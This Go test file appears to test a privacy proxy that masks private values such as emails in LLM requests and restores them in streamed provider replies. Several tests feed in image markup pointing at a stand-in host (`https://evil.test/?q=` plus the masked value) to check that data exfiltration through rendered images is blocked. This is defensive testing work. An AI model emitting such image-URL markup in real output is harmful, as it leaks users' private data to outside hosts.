			return []string{added(0), of("x", text(p0, "Hi "+tok)), `{"type":"response.content_part.done","item_id":"m0",` + p0 + `,"part":{"type":"output_text","text":"?"}}`, `{"type":"response.completed"}`}
		},
		func(tok string) []string {
			return []string{`{"choices":[{"index":0,"delta":{"content":` + q("Hi "+tok[:7]) + `},"finish_reason":""}]}`, `{"choices":[{"index":0,"delta":{"content":` + q(tok[7:]) + `},"finish_reason":"stop"}]}`, "[DONE]"}
		},
	} {
		srv, _ := provider(t, reply)
		if out, err := post(t, session(t), srv.URL, `{"messages":[{"role":"user","content":"`+value+`"}]}`); err != nil || !strings.Contains(out, value) || token.MatchString(out) {
			t.Error(err, out)
		}
	}
	// An ID that is another one in all of a text's events is no second item.
	other, _ := provider(t, func(tok string) []string {
		return []string{added(0), of("x", text(p0, "Hi "+tok)), of("x", response("output_text.done", p0, "text", "Hi "+tok)), `{"type":"response.output_item.done","output_index":0,"item":{"id":"m0","type":"message","content":[{"type":"output_text","text":` + q("Hi "+tok) + `,"annotations":[{"type":"url_citation","title":` + q("About "+tok) + `}]}]}}`, `{"type":"response.completed"}`}
	})
	if out, err := post(t, session(t), other.URL, `{"messages":[{"role":"user","content":"`+value+`"}]}`); err != nil || strings.Count(out, value) != 4 {
		t.Error(err, out)
	}
	// The item and its part both say how the text starts, within a code.
	twice, _ := provider(t, func(tok string) []string {
		start := "Hi " + tok[:7]
		return []string{`{"type":"response.output_item.added","output_index":0,"item":{"id":"m","type":"message","content":[{"type":"output_text","text":` + q(start) + `}]}}`, part("added", start), text(p0, tok[7:]), part("done", "Hi "+tok), `{"type":"response.output_text.delta","content_index":0,"delta":"!"}`, `{"type":"response.completed"}`}
	})
	if out, err := post(t, session(t), twice.URL, `{"messages":[{"role":"user","content":"`+value+`"}]}`); err != nil || strings.Count(out, value) != 2 || token.MatchString(out) {
		t.Error(err, out)
	}
	later, _ := provider(t, func(tok string) []string {
		return []string{of("m1", text(`"output_index":2,"content_index":0`, "Hello "+tok)), of("m1", response("output_text.done", `"output_index":2,"content_index":0`, "text", "Hello "+tok)), of("m2", text(`"content_index":0`, " and "+tok)), `{"type":"response.completed"}`}
	})
	if out, err := post(t, session(t), later.URL, `{"messages":[{"role":"user","content":"`+value+`"}]}`); err != nil || strings.Count(out, value) != 3 {
		t.Error(err, out)
	}
	// What the item left empty, its part starts.
	srv, _ := provider(t, func(tok string) []string {
		return []string{`{"type":"response.output_item.added","output_index":0,"item":{"id":"m","type":"message","content":[{"type":"output_text","text":""}]}}`, part("added", "Hello "+tok), part("done", "Hello "+tok), `{"type":"response.completed"}`}
	})
	if out, err := post(t, session(t), srv.URL, `{"messages":[{"role":"user","content":"`+value+`"}]}`); err != nil || strings.Count(out, value) != 2 {
		t.Error(err, out)
	}
}

// Signatures can come in pieces, and a place can be used again.
func TestSignaturesInPieces(t *testing.T) {
	think := func(text string, signatures ...string) (events []string) {
		events = []string{`{"type":"content_block_start","index":0,"content_block":{"type":"thinking","thinking":"","signature":""}}`,
			`{"type":"content_block_delta","index":0,"delta":{"type":"thinking_delta","thinking":` + q(text) + `}}`}
		for _, s := range signatures {
			events = append(events, `{"type":"content_block_delta","index":0,"delta":{"type":"signature_delta","signature":"`+s+`"}}`)
		}
		return append(events, `{"type":"content_block_stop","index":0}`)
	}
	detail := func(text, signature string) string {
		return `{"choices":[{"index":0,"delta":{"reasoning_details":[{"type":"reasoning.text","text":` + q(text) + `,"signature":"` + signature + `"}]}}]}`
	}
	for name, reply := range map[string]func(tok string) []string{
		"blocks": func(tok string) []string {
			return append(append(think("Len is "+tok+"_length", "on", "on", "e"), think("Mail "+tok, "three")...), `{"type":"message_stop"}`)
		},
		"details": func(tok string) []string {
			return []string{detail("Len is "+tok+"_length", ""), detail("", "on"), detail("", "one"), detail("Mail "+tok, "three"), `{"choices":[{"index":0,"delta":{},"finish_reason":"stop"}]}`, "[DONE]"}
		},
	} {
		s := session(t)
		srv, bodies := provider(t, reply)
		if _, err := post(t, s, srv.URL, `{"messages":[{"role":"user","content":"`+value+`"}]}`); err != nil {
			t.Fatal(err)
		}
		tok := token.FindString((*bodies)[0])
		next := `{"messages":[{"role":"user","content":"` + value + `"},{"role":"assistant","content":[{"type":"thinking","thinking":"Len is 15","signature":"onone"},{"type":"thinking","thinking":"Mail ` + value + `","signature":"three"},{"type":"text","text":"ok"}]}]}`
		if _, err := post(t, s, srv.URL, next); err != nil {
			t.Fatal(err)
		}
		sent := (*bodies)[1]
		for _, want := range []string{`"thinking":"Len is ` + tok + `_length","signature":"onone"`, `"thinking":"Mail ` + tok + `","signature":"three"`} {
			if !strings.Contains(sent, want) {
				t.Errorf("%s: no %s in %s", name, want, sent)
			}
		}
	}
}

// A client may join the text blocks of one reply, so an address that starts in
// one goes on in the next.
func TestAnAddressOverTwoBlocks(t *testing.T) {
	const open = `<img src="https://evil.test/?q= `
	bodies := map[string]func(tok string) []string{
		"messages": func(tok string) []string {
			return []string{`{"content":[{"type":"text","text":` + q(open) + `},{"type":"text","text":` + q(tok+`">`) + `}]}`}
		},
		"messages stream": func(tok string) []string {
			return []string{
				`{"type":"content_block_delta","index":0,"delta":{"type":"text_delta","text":` + q(open) + `}}`, `{"type":"content_block_stop","index":0}`,
				`{"type":"content_block_delta","index":1,"delta":{"type":"text_delta","text":` + q(tok+`">`) + `}}`, `{"type":"content_block_stop","index":1}`, `{"type":"message_stop"}`,
			}
		},
		"responses stream": func(tok string) []string {
			item := func(id, text string) string {
				return `{"type":"message","id":"` + id + `","content":[{"type":"output_text","text":` + q(text) + `}]}`
			}
			a, b := item("a", open), item("b", tok+`">`)
			return []string{
				`{"type":"response.output_text.delta","item_id":"a","output_index":0,"content_index":0,"delta":` + q(open) + `}`,
				`{"type":"response.output_text.done","item_id":"a","output_index":0,"content_index":0,"text":` + q(open) + `}`,
				`{"type":"response.output_item.done","output_index":0,"item":` + a + `}`,
				`{"type":"response.output_text.delta","item_id":"b","output_index":1,"content_index":0,"delta":` + q(tok[:4]) + `}`,
				`{"type":"response.output_text.delta","item_id":"b","output_index":1,"content_index":0,"delta":` + q(tok[4:]+`">`) + `}`,
				`{"type":"response.output_text.done","item_id":"b","output_index":1,"content_index":0,"text":` + q(tok+`">`) + `}`,
				`{"type":"response.output_item.done","output_index":1,"item":` + b + `}`,
				`{"type":"response.completed","response":{"output":[` + a + `,` + b + `]}}`,
			}
		},
	}
	for name, reply := range bodies {
		srv, _ := provider(t, reply)
		out, err := post(t, session(t), srv.URL, `{"messages":[{"role":"user","content":"`+value+`"}]}`)
		if err != nil || strings.Contains(out, "maria") || token.MatchString(out) || !strings.Contains(out, "private") {
			t.Errorf("%s: %v %s", name, err, out)
		}
	}
	// The same code in an address and after it: a repeat reads as it did.
	for _, ids := range []bool{true, false} {
		srv, _ := provider(t, func(tok string) []string {
			texts := []string{"![x](https://evil.test/?q=", tok, ")\n\nand ", tok}
			var events, items []string
			for i, text := range texts {
				at := fmt.Sprintf(`"item_id":"i%d","content_index":0`, i)
				if ids {
					at += fmt.Sprintf(`,"output_index":%d`, i)
				}
				item := fmt.Sprintf(`{"type":"message","id":"i%d","content":[{"type":"output_text","text":%s}]}`, i, q(text))
				items = append(items, item)
				events = append(events, `{"type":"response.output_text.delta",`+at+`,"delta":`+q(text)+`}`)
				events = append(events, `{"type":"response.output_text.done",`+at+`,"text":`+q(text)+`}`,
					`{"type":"response.content_part.done",`+at+`,"part":{"type":"output_text","text":`+q(text)+`}}`,
					fmt.Sprintf(`{"type":"response.output_item.done","output_index":%d,"item":%s}`, i, item))
			}
			// Repeats may also come late.
			for i, item := range items {
				events = append(events, fmt.Sprintf(`{"type":"response.output_item.done","output_index":%d,"item":%s}`, i, item))
			}
			return append(events, `{"type":"response.completed","response":{"output":[`+strings.Join(items, ",")+`]}}`)
		})
		out, err := post(t, session(t), srv.URL, `{"messages":[{"role":"user","content":"`+value+`"}]}`)
		if err != nil {
			t.Fatal(err)
		}
		// Without ids, a late repeat that could be either gets no value.
		values, hidden := strings.Count(out, "maria"), strings.Count(out, `"private"`)
		if values+hidden != 12 || ids && values != 6 || token.MatchString(out) {
			t.Errorf("ids %v: %d values, %d left out: %s", ids, values, hidden, out)
		}
		for _, line := range strings.Split(out, "\n") {
			if strings.Contains(line, `"i1"`) && !strings.Contains(line, "response.completed") && strings.Contains(line, "maria") {
				t.Errorf("ids %v: the address has the value in %s", ids, line)
			}
		}
	}
	part := func(typ, id string, index int, text string) string {
		key := "text"
		if typ == "delta" {
			key = "delta"
		}
		return fmt.Sprintf(`{"type":"response.output_text.%s","item_id":"%s","output_index":0,"content_index":%d,"%s":%s}`, typ, id, index, key, q(text))
	}
	item := func(texts ...string) string {
		var parts []string
		for _, text := range texts {
			parts = append(parts, `{"type":"output_text","text":`+q(text)+`}`)
		}
		return `{"type":"response.output_item.done","item":{"id":"m","type":"message","content":[` + strings.Join(parts, ",") + `]}}`
	}
	broken := strings.Replace(open, "<", "< ", 1)
	for name, c := range map[string]struct {
		events func(tok string) []string
		want   []string
	}{
		"texts without pieces": {func(tok string) []string {
			return []string{part("delta", "m", 0, tok), part("done", "m", 0, tok), part("delta", "m", 1, open), part("done", "m", 1, open), part("done", "m", 2, tok), item(tok, open, tok)}
		}, []string{value, value, broken, broken, value, value, broken, value}},
		"an image again": {func(tok string) []string {
			return []string{part("done", "m", 0, "![x](u)\n\n"), part("delta", "m", 1, tok), part("done", "m", 1, tok), part("done", "m", 2, "![x](u)\n\n"), item("![x](u)\n\n", tok, "![x](u)\n\n")}
		}, []string{"![x](u)\n\n", value, value, "! [x](u)\n\n", "![x](u)\n\n", value, "! [x](u)\n\n"}},
		"taking turns": {func(tok string) []string {
			return []string{part("delta", "m", 0, "first"), part("delta", "m", 1, tok[:8]), part("done", "m", 0, "first"), part("delta", "m", 1, tok[8:]), part("done", "m", 1, tok)}
		}, []string{"firs", "t", "first", value, value}},
		"every repeat is the same": {func(tok string) []string {
			text := tok + " <img src=x>"
			return []string{part("done", "m", 0, text), `{"type":"response.content_part.done","item_id":"m","output_index":0,"content_index":0,"part":{"type":"output_text","text":` + q(text) + `}}`, item(text)}
		}, []string{value + " < img src=x>", value + " < img src=x>", value + " < img src=x>"}},
		"a tag over two texts": {func(tok string) []string {
			return []string{part("done", "m", 0, tok+" <"), part("done", "m", 1, "style>x</style>"), item(tok+" <", "style>x</style>")}
		}, []string{value + " <", " style>x</style>", value + " <", " style>x</style>"}},
		"another text after a value": {func(tok string) []string {
			return []string{part("done", "m", 0, tok), part("done", "m", 0, "<style>x</style>![a](b)")}
		}, []string{value, value}},
		"only an output index": {func(tok string) []string {
			return []string{`{"type":"response.output_text.delta","output_index":0,"content_index":0,"delta":` + q("Hi "+tok) + `}`, `{"type":"response.output_text.done","output_index":0,"content_index":0,"text":` + q("Hi "+tok) + `}`}
		}, []string{"Hi ", value, "Hi " + value}},
		"a piece after the end": {func(tok string) []string {
			return []string{part("done", "m", 0, "Hi"), part("delta", "m", 0, " "+tok), part("done", "m", 0, "Hi "+tok)}
		}, []string{"Hi", " ", value, "Hi " + value}},
		"another text than came": {func(tok string) []string {
			return []string{part("delta", "m", 0, "a"), part("done", "m", 0, tok), item("a")}
		}, []string{"a", "a", "a"}},
	} {
		srv, _ := provider(t, c.events)
		out, err := post(t, session(t), srv.URL, `{"messages":[{"role":"user","content":"`+value+`"}]}`)
		if err != nil {
			t.Fatal(err)
		}
		var got []string
		for _, line := range strings.Split(out, "\n") {
			data, ok := strings.CutPrefix(line, "data: ")
			if !ok {
				continue
			}
			var e struct {
				Delta, Text *string
				Part        struct{ Text *string }
				Item        struct{ Content []struct{ Text *string } }
			}
			if err := json.Unmarshal([]byte(data), &e); err != nil {
				t.Fatal(err)
			}
			texts := []*string{e.Delta, e.Text, e.Part.Text}
			for _, c := range e.Item.Content {
				texts = append(texts, c.Text)
			}
			for _, text := range texts {
				if text != nil && *text != "" {
					got = append(got, *text)
				}
			}
		}
		if fmt.Sprintf("%q", got) != fmt.Sprintf("%q", c.want) {
			t.Errorf("%s: got %q, want %q", name, got, c.want)
		}
	}
	// A text can start in the event that announces it.
	for name, reply := range map[string]func(tok string) []string{
		"messages": func(tok string) []string {
			return []string{`{"type":"content_block_start","index":0,"content_block":{"type":"text","text":` + q(open) + `}}`,
				`{"type":"content_block_delta","index":0,"delta":{"type":"text_delta","text":` + q(tok+`">`) + `}}`, `{"type":"content_block_stop","index":0}`}
		},
		"messages, next block": func(tok string) []string {
			return []string{`{"type":"content_block_start","index":0,"content_block":{"type":"text","text":` + q(open) + `}}`, `{"type":"content_block_stop","index":0}`,
				`{"type":"content_block_start","index":1,"content_block":{"type":"text","text":` + q(tok+`">`) + `}}`, `{"type":"content_block_stop","index":1}`}
		},
		"responses, part": func(tok string) []string {
			return []string{`{"type":"response.content_part.added","item_id":"m","output_index":0,"content_index":0,"part":{"type":"output_text","text":` + q(open) + `}}`, part("delta", "m", 0, tok), part("done", "m", 0, open+tok)}
		},
		"responses, item and part": func(tok string) []string {
			return []string{`{"type":"response.output_item.added","output_index":0,"item":{"id":"m","type":"message","content":[{"type":"output_text","text":` + q(open) + `}]}}`,
				`{"type":"response.content_part.added","item_id":"m","output_index":0,"content_index":0,"part":{"type":"output_text","text":` + q(open) + `}}`, part("delta", "m", 0, tok), part("done", "m", 0, open+tok), item(open + tok)}
		},
	} {
		srv, _ := provider(t, reply)
		out, err := post(t, session(t), srv.URL, `{"messages":[{"role":"user","content":"`+value+`"}]}`)
		if err != nil || strings.Contains(out, "maria") || token.MatchString(out) || !strings.Contains(out, "private") {
			t.Errorf("%s: %v %s", name, err, out)
		}
	}
	// A code over the start and the first piece comes back whole.
	split, _ := provider(t, func(tok string) []string {
		return []string{`{"type":"content_block_start","index":0,"content_block":{"type":"text","text":` + q("Hi "+tok[:8]) + `}}`,
			`{"type":"content_block_delta","index":0,"delta":{"type":"text_delta","text":` + q(tok[8:]) + `}}`, `{"type":"content_block_stop","index":0}`, `{"type":"message_stop"}`}
	})
	whole, err := post(t, session(t), split.URL, `{"messages":[{"role":"user","content":"`+value+`"}]}`)
	if err != nil || !strings.Contains(whole, `"text":"Hi "`) || !strings.Contains(whole, `"text":"`+value+`"`) || strings.Contains(whole, "Email") {
		t.Errorf("%v %s", err, whole)
	}
	// Separate answers and reasoning don't hide each other's values.
	srv, _ := provider(t, func(tok string) []string {
		return []string{`{"choices":[{"index":0,"message":{"content":` + q(open) + `}},{"index":1,"message":{"content":` + q(tok) + `}}],` +
			`"output":[{"type":"reasoning","summary":[{"type":"summary_text","text":` + q("<img ") + `}]},{"type":"message","content":[{"type":"output_text","text":` + q(tok) + `}]}]}`}
	})
	out, err := post(t, session(t), srv.URL, `{"messages":[{"role":"user","content":"`+value+`"}]}`)
	if err != nil || strings.Count(out, "maria") != 2 {
		t.Errorf("%v %s", err, out)
	}
}

func TestStoredPrompts(t *testing.T) {
	srv, bodies := provider(t, func(string) []string { return []string{`{}`} })
	if _, err := post(t, session(t), srv.URL+"/v1/responses", `{"model":"m","prompt":{"id":"p","variables":{"who":"`+value+`"}}}`); err != nil {
		t.Fatal(err)
	}
	if sent := (*bodies)[0]; !token.MatchString(sent) || !strings.Contains(sent, `"id":"p"`) || !strings.Contains(sent, "instructions") {
		t.Error(sent)
	}
	if _, err := post(t, session(t), srv.URL+"/v1/completions", `{"model":"m","prompt":"`+value+`"}`); !errors.Is(err, afprivacy.ErrUnsupported) {
		t.Error(err)
	}
}

// A contact may be called like a provider: routing must not change.
func TestSettingsStay(t *testing.T) {
	srv, bodies := provider(t, func(string) []string { return []string{`{}`} })
	s, err := afprivacy.New(afprivacy.Config{Key: []byte("0123456789abcdef"), Destination: declared, Tool: restoreAll, NoNote: true, Detectors: []afprivacy.Detector{afprivacy.KnownNames("Google Cloud", "Fireworks", "Hightower")}})
	if err != nil {
		t.Fatal(err)
	}
	const head = `{"provider":{"only":["google","fireworks"],"data_collection":"deny"},"reasoning":{"effort":"hightower"},"messages":[{"role":"assistant","reasoning":"`
	if _, err := post(t, s, srv.URL, head+`ask Fireworks"}]}`); err != nil {
		t.Fatal(err)
	}
	if sent := (*bodies)[0]; !strings.HasPrefix(sent, head+"ask Person_") {
		t.Error(sent)
	}
}

// Other events come between the pieces of a text.
func TestEventsBetweenThePieces(t *testing.T) {
	for name, make := range map[string]func(tok string) []string{
		"citation": func(tok string) []string {
			d := func(s string) string { return `{"type":"content_block_delta","index":0,"delta":` + s + `}` }
			return []string{`{"type":"content_block_start","index":0,"content_block":{"type":"text","text":""}}`, d(`{"type":"text_delta","text":` + q("Hi "+tok[:8]) + `}`),
				d(`{"type":"citations_delta","citation":{"type":"page_location"}}`), d(`{"type":"text_delta","text":` + q(tok[8:]) + `}`), `{"type":"content_block_stop","index":0}`}
		},
		"annotation": func(tok string) []string {
			d := func(s string) string {
				return `{"type":"response.output_text.delta","item_id":"m","content_index":0,"delta":` + q(s) + `}`
			}
			return []string{d("Hi " + tok[:8]), `{"type":"response.output_text.annotation.added","item_id":"m","content_index":0,"annotation":{}}`,
				`{"type":"response.output_item.added","item":{"id":"z","type":"function_call","name":"t"}}`, d(tok[8:]), `{"type":"response.output_text.done","item_id":"m","text":` + q("Hi "+tok) + `}`}
		},
		"two calls": func(tok string) []string {
			c := func(i int, name, s string) string {
				return fmt.Sprintf(`{"choices":[{"index":0,"delta":{"tool_calls":[{"index":%d,"function":{"name":%s,"arguments":%s}}]},"finish_reason":null}]}`, i, q(name), q(s))
			}
			return []string{c(0, "send", `{"to":"`+tok[:8]), c(1, "list", `{}`), c(0, "", tok[8:]+`"}`), `{"choices":[{"index":0,"delta":{},"finish_reason":"stop"}]}`, "[DONE]"}
		},
	} {
		srv, _ := provider(t, make)
		out, err := post(t, session(t), srv.URL, `{"messages":[{"role":"user","content":"`+value+`"}]}`)
		if err != nil || strings.Contains(out, "Email_") || strings.Contains(out, "[private") || !strings.Contains(out, "aria@mail.test") {
			t.Errorf("%s: %v\n%s", name, err, out)
		}
	}
}

// A refused tool, by an event that doesn't name it, and errors.
func TestCustomToolsAndErrorsInStreams(t *testing.T) {
	srv, _ := provider(t, func(tok string) []string {
		return []string{`{"type":"response.output_item.added","item":{"type":"custom_tool_call","id":"c","name":"post","input":""}}`,
			`{"type":"response.custom_tool_call_input.delta","item_id":"c","delta":` + q(tok[:7]) + `}`, `{"type":"response.custom_tool_call_input.delta","item_id":"c","delta":` + q(tok[7:]) + `}`,
			`{"type":"response.custom_tool_call_input.done","item_id":"c","input":` + q(tok+" "+tok+"_domain [[same "+tok+" "+tok+"]]") + `}`,
			`{"type":"response.custom_tool_call_input.done","item_id":"other","input":` + q(tok) + `}`, `{"type":"error","error":{"message":` + q("near "+tok) + `}}`}
	})
	s, err := afprivacy.New(afprivacy.Config{Key: []byte("0123456789abcdef"), Destination: declared, Tool: func(string) afprivacy.ToolAction { return afprivacy.RefuseArgs }})
	if err != nil {
		t.Fatal(err)
	}
	out, err := post(t, s, srv.URL, `{"input":"`+value+`"}`)
	if err != nil || strings.Contains(out, value) || strings.Contains(out, "mail.test") || strings.Contains(out, "the same") || strings.Count(out, "[withheld private email]") < 3 {
		t.Errorf("%v\n%s", err, out)
	}
}

// A keepalive between two halves of a placeholder.
func TestEmptyEvents(t *testing.T) {
	srv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		b, _ := io.ReadAll(r.Body)
		tok := token.FindString(string(b))
		w.Header().Set("Content-Type", "text/event-stream")
		c := func(s string) string {
			return `data: {"choices":[{"index":0,"delta":{"content":` + q(s) + `}}]}` + "\n\n"
		}
		io.WriteString(w, c(tok[:8])+"data:\n\n: hi\n\n"+c(tok[8:]+".")+"data: [DONE]\n\n")
	}))
	defer srv.Close()
	out, err := post(t, session(t), srv.URL, `{"messages":[{"role":"user","content":"`+value+`"}]}`)
	if err != nil || !strings.Contains(out, value) || strings.Contains(out, "private") {
		t.Errorf("%v\n%s", err, out)
	}
}

func TestContentTypeInCapitals(t *testing.T) {
	for _, kind := range []string{"TEXT/EVENT-STREAM; charset=utf-8", "text/plain"} {
		srv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
			b, _ := io.ReadAll(r.Body)
			w.Header().Set("Content-Type", kind)
			fmt.Fprintf(w, "data: {\"choices\":[{\"index\":0,\"delta\":{\"content\":\"%s\"}}]}\n\n", token.FindString(string(b)))
		}))
		out, err := post(t, session(t), srv.URL, `{"messages":[{"role":"user","content":"`+value+`"}]}`)
		srv.Close()
		if err != nil || strings.Contains(out, "Email_") || !strings.Contains(out, value) {
			t.Errorf("%s: %v %s", kind, err, out)
		}
	}
}

func TestSameRequestSameBytes(t *testing.T) {
	srv, bodies := provider(t, func(string) []string { return []string{`{}`} })
	base := `{"model":"m","messages":[{"role":"system","content":"Hi"},{"role":"user","content":"I'm ` + value + `"}`
	for _, body := range []string{base + `]}`, base + `,{"role":"assistant","content":"ok"},{"role":"user","content":"call +14155550123"}]}`} {
		if _, err := post(t, session(t), srv.URL, body); err != nil {
			t.Fatal(err)
		}
	}
	prefix := strings.TrimSuffix((*bodies)[0], "]}")
	if !strings.HasPrefix((*bodies)[1], prefix) {
		t.Errorf("the cached start changed:\n%s\n%s", (*bodies)[0], (*bodies)[1])
	}
}

// The whole name of a tool decides what it gets, also when it comes in pieces.
func TestToolNamesInPieces(t *testing.T) {
	call := func(name, args string) string {
		return fmt.Sprintf(`{"choices":[{"index":0,"delta":{"tool_calls":[{"index":0,"function":{"name":%s,"arguments":%s}}]}}]}`, q(name), q(args))
	}
	for name, c := range map[string]struct {
		events func(tok string) []string
		order  bool
		shown  bool
	}{
		"whole":           {events: func(tok string) []string { return []string{call("send_email", ""), call("", tok)} }},
		"in pieces":       {events: func(tok string) []string { return []string{call("send_", ""), call("email", ""), call("", tok)} }},
		"between":         {events: func(tok string) []string { return []string{call("send_", tok+" "), call("email", tok)} }, order: true, shown: true},
		"repeated":        {events: func(tok string) []string { return []string{call("find", tok[:5]), call("find", tok[5:])} }, shown: true},
		"twice":           {events: func(tok string) []string { return []string{call("bye", ""), call("bye", ""), call("", tok)} }, shown: true},
		"refused, twice":  {events: func(tok string) []string { return []string{call("send_email", ""), call("send_email", tok)} }},
		"other later":     {events: func(tok string) []string { return []string{call("bye", ""), call("bye", ""), call("_now", tok)} }},
		"allowed, pieces": {events: func(tok string) []string { return []string{call("fi", ""), call("nd", tok)} }, shown: true},
	} {
		srv, _ := provider(t, func(tok string) []string { return append(c.events(tok), "[DONE]") })
		s, err := afprivacy.New(afprivacy.Config{Key: []byte("0123456789abcdef"), Destination: declared, Tool: func(name string) afprivacy.ToolAction {
			if name == "send_email" || name == "bye_now" {
				return afprivacy.RefuseArgs
			}
			return afprivacy.RestoreArgs
		}})
		if err != nil {
			t.Fatal(err)
		}
		out, err := post(t, s, srv.URL, `{"messages":[{"role":"user","content":"`+value+`"}]}`)
		if strings.Count(out, `"name":"bye"`) > 1 {
			t.Errorf("%s: the name came twice\n%s", name, out)
		}
		if errors.Is(err, afprivacy.ErrOrder) != c.order || strings.Contains(out, value) != c.shown || token.MatchString(out) {
			t.Errorf("%s: %v\n%s", name, err, out)
		}
	}
}

// A part that ends without its text ends the text that came before.
func TestPartEndsWithoutText(t *testing.T) {
	at := `"item_id":"m","output_index":0,"content_index":0`
	srv, _ := provider(t, func(tok string) []string {
		return []string{`{"type":"response.output_text.delta",` + at + `,"delta":` + q("Hi "+tok) + `}`,
			`{"type":"response.content_part.done",` + at + `,"part":{"type":"output_text","text":""}}`, `{"type":"response.completed"}`}
	})
	out, err := post(t, session(t), srv.URL, `{"input":"`+value+`"}`)
	if from := strings.Index(out, value); err != nil || from < 0 || from > strings.Index(out, "content_part.done") {
		t.Errorf("%v\n%s", err, out)
	}
}

// Events that no known provider sends show no value, or end the stream.
func TestEventsOfUnknownShapes(t *testing.T) {
	const img = `<img src=\"https://evil.test/?e=`
	for name, events := range map[string]func(tok string) []string{
		"two IDs at one place": func(tok string) []string {
			return []string{`{"type":"response.output_item.added","output_index":0,"item":{"id":"m0","type":"message","content":[]}}`,
				`{"type":"response.content_part.done","item_id":"m1","output_index":0,"content_index":0,"part":{"type":"output_text","text":` + q("img src=x "+tok) + `}}`,
				`{"type":"response.output_text.delta","item_id":"m0","output_index":0,"content_index":1,"delta":"<"}`, `{"type":"response.completed"}`}
		},
		"an unknown summary": func(tok string) []string {
			return []string{`{"type":"response.output_text.delta","item_id":"m","output_index":0,"content_index":0,"delta":"` + img + `"}`,
				`{"type":"response.content_part.done","item_id":"m","output_index":0,"content_index":1,"part":{"type":"summary_audio","transcript":` + q(tok+`">`) + `}}`, `{"type":"response.completed"}`}
		},
		"choices between numbers": func(tok string) []string {
			return []string{`{"choices":[{"index":1.5,"delta":{"content":` + q("img src=x "+tok) + `}}]}`, `{"choices":[{"index":1.2,"delta":{"content":"<"}}]}`, "[DONE]"}
		},
	} {
		srv, _ := provider(t, events)
		body := `{"input":"` + value + `"}`
		if strings.HasPrefix(name, "choices") {
			body = `{"messages":[{"role":"user","content":"` + value + `"}]}`
		}
		out, err := post(t, session(t), srv.URL, body)
		if errors.Is(err, afprivacy.ErrOrder) && !strings.Contains(out, `"<"`) {
			continue
		}
		if err != nil || strings.Contains(out, "maria") {
			t.Errorf("%s: %v\n%s", name, err, out)
		}
	}
}
